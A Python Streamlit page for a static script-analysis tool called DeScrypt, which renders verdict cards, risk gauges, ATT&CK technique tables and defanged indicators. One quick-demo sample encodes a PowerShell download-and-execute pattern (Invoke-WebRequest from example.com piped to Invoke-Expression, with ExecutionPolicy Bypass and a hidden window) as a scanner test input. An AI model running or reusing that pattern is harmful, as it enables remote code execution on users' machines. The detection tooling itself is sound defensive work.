"""Streamlit Verdict Report page (popup template) for DeScrypt Milestone 5."""

from __future__ import annotations

import base64
import html
import json
import sys
from pathlib import Path
from typing import Any

import streamlit as st

_ROOT_DIR = Path(__file__).resolve().parent.parent.parent
if str(_ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(_ROOT_DIR))

from descrypt.analysis import AnalysisConfig, Report, Verdict, analyze

_DATASET_DIR = _ROOT_DIR / "dataset"
_MANIFEST_PATH = _DATASET_DIR / "ground_truth.json"

_VERDICT_BADGE: dict[Verdict, tuple[str, str, str]] = {
    Verdict.SAFE: ("#DCFCE7", "#166534", "#22C55E"),
    Verdict.SUSPICIOUS: ("#FEF3C7", "#92400E", "#F59E0B"),
    Verdict.FLAGGED: ("#FEE2E2", "#991B1B", "#EF4444"),
    Verdict.COULD_NOT_SCAN: ("#E2E8F0", "#334155", "#94A3B8"),
}

_DEMO_FLAGGED_PS = base64.b64encode(
    (
        "# Inert pattern demo\n"
        "$u = 'http://example.com/update'\n"
        "$r = Invoke-WebRequest -Uri $u\n"
        "Invoke-Expression $r.Content\n"
        "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden"
    ).encode("utf-16le")
).decode("ascii")

_QUICK_DEMOS: dict[str, str] = {
    "Hand-built High-Risk Demo": f'powershell.exe -NoProfile -EncodedCommand "{_DEMO_FLAGGED_PS}"',
    "Benign Base64 Config": (
        '// Legitimate config\n'
        'const cfg = "eyJ0aGVtZSI6InNreS1ibHVlIiwic2l0ZSI6ImV4YW1wbGUuY29tIn0=";\n'
        'console.log(JSON.parse(atob(cfg)).theme);'
    ),
}


def _inject_verdict_css() -> None:
    st.markdown(
        """
        <style>
        .stApp { background-color: #F0F9FF; color: #0C4A6E; }
        .block-container { max-width: 1120px; padding-top: 2rem; padding-bottom: 3rem; }
        .vr-header {
            display: flex; align-items: center; justify-content: space-between;
            flex-wrap: wrap; gap: 0.75rem; margin-bottom: 0.9rem;
        }
        .vr-title { font-size: 2.05rem; font-weight: 800; color: #0C4A6E; margin: 0; }
        .vr-subtitle { color: #0369A1; font-size: 0.98rem; margin: 0.2rem 0 0 0; }
        .safety-pill {
            display: inline-flex; align-items: center; gap: 0.45rem;
            background-color: #E0F2FE; color: #0369A1; border: 1px solid #7DD3FC;
            border-radius: 999px; padding: 0.4rem 0.95rem; font-size: 0.88rem; font-weight: 600;
        }
        .verdict-popup-card {
            background-color: #FFFFFF; border: 1.5px solid #38BDF8; border-radius: 18px;
            padding: 1.35rem 1.5rem; box-shadow: 0 6px 20px rgba(14, 116, 144, 0.08);
            margin-bottom: 1rem;
        }
        .verdict-badge {
            display: inline-block; padding: 0.42rem 1.1rem; border-radius: 999px;
            font-size: 1.15rem; font-weight: 800; letter-spacing: 0.04em;
        }
        .what-to-do-box {
            border-radius: 14px; padding: 1rem 1.2rem; margin-top: 0.75rem;
            font-weight: 700; font-size: 0.98rem;
        }
        .compact-layer {
            background: linear-gradient(180deg, #E0F2FE 0%, #FFFFFF 100%);
            border: 1px solid #38BDF8; border-radius: 12px; padding: 0.6rem 0.8rem;
            font-size: 0.82rem; color: #0C4A6E;
        }
        .stTextArea textarea {
            background-color: #FFFFFF !important; color: #0C4A6E !important;
            border: 1.5px solid #7DD3FC !important; border-radius: 14px !important;
            font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace !important;
        }
        </style>
        """,
        unsafe_allow_html=True,
    )


def _render_risk_gauge(score: int, verdict: Verdict) -> str:
    clamped = max(0, min(100, score))
    arc_len = 188.5
    filled = arc_len * (clamped / 100.0)
    _, stroke, _ = _VERDICT_BADGE[verdict]
    return f"""
    <div style="display:flex; flex-direction:column; align-items:center;">
      <svg width="170" height="102" viewBox="0 0 160 98" aria-label="Risk score gauge">
        <path d="M 20 82 A 60 60 0 0 1 140 82" fill="none" stroke="#E0F2FE" stroke-width="14" stroke-linecap="round"/>
        <path d="M 20 82 A 60 60 0 0 1 140 82" fill="none" stroke="{stroke}" stroke-width="14" stroke-linecap="round"
              stroke-dasharray="{filled:.1f} {arc_len:.1f}"/>
        <text x="80" y="66" text-anchor="middle" font-size="24" font-weight="800" fill="#0C4A6E">{clamped}</text>
        <text x="80" y="86" text-anchor="middle" font-size="11" font-weight="600" fill="#0369A1">RISK / 100</text>
      </svg>
    </div>
    """


def render_verdict_card(report: Report) -> None:
    """Self-contained verdict card designed for reuse as the extension popup."""
    bg, fg, border = _VERDICT_BADGE[report.verdict]
    langs = ", ".join(report.languages) if report.languages else "unknown"

    c_left, c_right = st.columns([1.65, 1.0], gap="medium")
    with c_left:
        st.markdown(
            f"""
            <div class="verdict-popup-card">
                <span class="verdict-badge" style="background:{bg}; color:{fg}; border:1.5px solid {border};">
                    {html.escape(report.verdict.value)}
                </span>
                <div style="margin-top:0.75rem; font-size:1.18rem; font-weight:800; color:#0C4A6E;">
                    {html.escape(report.headline)}
                </div>
                <div style="margin-top:0.45rem; font-size:0.86rem; color:#0369A1;">
                    <strong>Languages:</strong> {html.escape(langs)} &nbsp;|&nbsp;
                    <strong>Layers peeled:</strong> {report.metadata.get('layers_peeled', 0)} &nbsp;|&nbsp;
                    <strong>Stop reason:</strong> {html.escape(report.stop_reason)}
                </div>
                <div class="what-to-do-box" style="background:{bg}; color:{fg}; border:1px solid {border};">
                    Recommended action: {html.escape(report.what_to_do)}
                </div>
            </div>
            """,
            unsafe_allow_html=True,
        )
    with c_right:
        st.markdown(
            f"""
            <div class="verdict-popup-card" style="text-align:center;">
                {_render_risk_gauge(report.score, report.verdict)}
                <div style="font-size:0.8rem; color:#0369A1;">
                    SHA-256: <code>{html.escape(str(report.metadata.get('sha256', ''))[:18])}...</code>
                </div>
            </div>
            """,
            unsafe_allow_html=True,
        )


def _load_samples() -> list[dict[str, Any]]:
    if not _MANIFEST_PATH.exists():
        return []
    return json.loads(_MANIFEST_PATH.read_text(encoding="utf-8")).get("samples", [])


def main() -> None:
    st.set_page_config(page_title="DeScrypt — Verdict Report", page_icon="🛡️", layout="wide")
    _inject_verdict_css()

    st.markdown(
        """
        <div class="vr-header">
            <div>
                <h1 class="vr-title">Verdict Report</h1>
                <p class="vr-subtitle">
                    Indicators, MITRE ATT&CK mapping, explainable risk score, and plain-English guidance
                </p>
            </div>
            <div class="safety-pill">&#128737;&#65039; Static analysis only. Scripts are never executed.</div>
        </div>
        """,
        unsafe_allow_html=True,
    )

    samples = _load_samples()
    source_mode = st.radio("Input source", ["Paste script text", "Choose dataset sample"], horizontal=True)
    lab_mode = st.checkbox("Lab mode (score reserved example.com / RFC 5737 indicators)", value=True)

    raw_text = ""
    if source_mode == "Choose dataset sample" and samples:
        labels = {
            s["sample_id"]: f"{s['sample_id']} | {s['label']} | {s['difficulty']} | {s['language']}"
            for s in samples
        }
        default_idx = next((i for i, s in enumerate(samples) if s["difficulty"] == "hard"), 0)
        sid = st.selectbox("Select sample", [s["sample_id"] for s in samples], index=default_idx, format_func=lambda k: labels[k])
        entry = next(s for s in samples if s["sample_id"] == sid)
        path = _DATASET_DIR / entry["file_path"]
        raw_text = path.read_text(encoding="utf-8") if path.exists() else ""
    else:
        if "vr_input" not in st.session_state:
            st.session_state["vr_input"] = ""
        cols = st.columns(len(_QUICK_DEMOS))
        for col, (lbl, snippet) in zip(cols, _QUICK_DEMOS.items()):
            with col:
                if st.button(lbl, use_container_width=True):
                    st.session_state["vr_input"] = snippet
                    st.session_state["vr_report"] = analyze(snippet.encode("utf-8"), AnalysisConfig(lab_mode=lab_mode))
        raw_text = st.text_area("Paste script to scan", key="vr_input", height=160)

    if st.button("Scan", type="primary"):
        st.session_state["vr_report"] = analyze(raw_text.encode("utf-8", errors="replace"), AnalysisConfig(lab_mode=lab_mode))

    report: Report | None = st.session_state.get("vr_report")
    if report is None:
        return

    st.divider()
    render_verdict_card(report)

    # Why section
    st.markdown("### Why This Verdict?")
    for idx, reason in enumerate(report.reasons, start=1):
        with st.expander(f"{idx}. {reason.text}", expanded=(idx == 1)):
            st.caption("Evidence IDs: " + ", ".join(f"`{eid}`" for eid in reason.evidence_ids))
            if reason.evidence_snippets:
                st.code("\n".join(reason.evidence_snippets), language="text")

    # Score breakdown chart + compact layer timeline
    col_score, col_chain = st.columns(2, gap="medium")
    with col_score:
        st.markdown("### Score Breakdown")
        if report.score_items:
            chart_data = {item.id: item.points for item in report.score_items if item.points != 0}
            if chart_data:
                st.bar_chart(chart_data, horizontal=True, color="#38BDF8")
            st.dataframe([item.to_dict() for item in report.score_items], use_container_width=True, hide_index=True)
        else:
            st.info("No risk points contributed.")

    with col_chain:
        st.markdown("### Unpacking Timeline Summary")
        if report.chain_summary:
            l_cols = st.columns(len(report.chain_summary), gap="small")
            for col, layer in zip(l_cols, report.chain_summary):
                with col:
                    st.markdown(
                        f"""
                        <div class="compact-layer">
                            <strong>L{layer['index']}: {html.escape(layer['effective_name'])}</strong><br>
                            {html.escape(layer['language_before'])} → {html.escape(layer['language_after'])}<br>
                            Read: {layer['readability_before']:.0f} → {layer['readability_after']:.0f}
                        </div>
                        """,
                        unsafe_allow_html=True,
                    )
        else:
            st.info("No obfuscation layers were peeled.")

    # Technique table
    st.markdown("### MITRE ATT&CK Techniques")
    if report.techniques:
        tech_rows = [
            {
                "Technique ID": t.technique_id,
                "Name": t.name,
                "Tactic": t.tactic,
                "Supporting Rules": ", ".join(t.behavior_ids),
                "Evidence": " | ".join(t.evidence_snippets[:2]),
            }
            for t in report.techniques
        ]
        st.dataframe(tech_rows, use_container_width=True, hide_index=True)
    else:
        st.info("No MITRE ATT&CK techniques mapped.")

    # Indicator table (defanged only — never clickable)
    st.markdown("### Extracted Indicators (Defanged)")
    if report.indicators:
        ind_rows = [
            {
                "Type": ind.type,
                "Defanged Value": ind.defanged,
                "Layer": ind.source_layer,
                "Category": ind.category,
                "Context Snippet": ind.snippet,
            }
            for ind in report.indicators
        ]
        st.dataframe(ind_rows, use_container_width=True, hide_index=True)
    else:
        st.info("No indicators extracted.")


if __name__ == "__main__":
    main()
